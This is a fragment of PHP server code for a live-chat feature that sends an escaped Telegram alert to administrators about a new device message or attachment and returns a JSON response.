                . "📲 <b>Device:</b> #" . (int)$devInfo['device_serial'] . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                . ($messageText !== '' ? ("📝 <b>Message:</b> " . htmlspecialchars(substr($messageText, 0, 350), ENT_QUOTES, 'UTF-8') . "\n") : '')
                . ($uploadMeta !== null ? ("📎 <b>Attachment:</b> " . htmlspecialchars($uploadMeta['file_name'], ENT_QUOTES, 'UTF-8') . "\n") : '')
                . "╚══════════════════════════════╝\n"
                . "👉 Reply privately in Admin Control Panel → Live Chat.";
            $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $alertText, 'parse_mode' => 'HTML']),
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT => 6,
            ]);
            curl_exec($ch);
            curl_close($ch);
        }
    }

    json_response([
        'ok' => true,
        'device_id' => $deviceId,
        'message' => $savedRow ? format_chat_row($savedRow, false) : null,
    ]);
}

json_response(['ok' => false, 'error' => 'Unknown action'], 400);
